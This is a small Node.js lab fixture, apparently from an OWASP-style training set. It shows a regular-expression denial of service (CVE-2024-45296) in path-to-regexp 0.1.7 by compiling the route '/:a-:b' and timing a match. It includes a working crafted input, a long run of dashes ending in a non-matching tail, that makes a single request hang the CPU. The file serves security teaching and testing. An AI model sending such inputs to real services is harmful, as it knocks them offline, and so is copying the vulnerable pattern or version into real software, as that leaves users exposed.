'use strict';
/*
 * ARES OWASP Lab 011 — ReDoS in path-to-regexp (component fixture)  [VULNERABLE]
 * CVE-2024-45296 · CWE-1333 (Inefficient Regular Expression Complexity) ·
 * OWASP Top 10 2021: A06:2021 - Vulnerable and Outdated Components.
 *
 * Minimal host around the REAL path-to-regexp library, pinned to 0.1.7 — the
 * version Express 4 ships. A router compiles a route pattern into a RegExp and
 * matches incoming paths against it.
 *
 * THE BUG: for a route with two adjacent parameters ("/:a-:b"), 0.1.7 emits
 *   /^\/(?:([^\/]+?))-(?:([^\/]+?))\/?$/i
 * whose two lazy groups over the same character class backtrack catastrophically
 * on a crafted path (a long run of '-' ending in a non-matching tail). A single
 * request pins a CPU for seconds — a denial-of-service primitive.
 *
 * Run: node app.js            -> benign match
 *      ATTACK_N=80000 node app.js  -> malicious input (observe the hang)
 */
const pathToRegexp = require('path-to-regexp'); // 0.1.7: module export IS the function
const ver = require('path-to-regexp/package.json').version;

const ROUTE = '/:a-:b';
const re = pathToRegexp(ROUTE);

const input = process.env.ATTACK_N
  ? '/' + '-'.repeat(Number(process.env.ATTACK_N)) + '/x'   // fail-forcing tail triggers backtracking
  : (process.env.MATCH_PATH || '/london-paris');

const t0 = process.hrtime.bigint();
const m = re.test(input);
const ms = Number(process.hrtime.bigint() - t0) / 1e6;

console.log(`version=${ver} route=${JSON.stringify(ROUTE)} regex=${re}`);
console.log(`inputLen=${input.length} match=${m} elapsed_ms=${ms.toFixed(1)}`);
console.log(`MS=${Math.round(ms)}`);
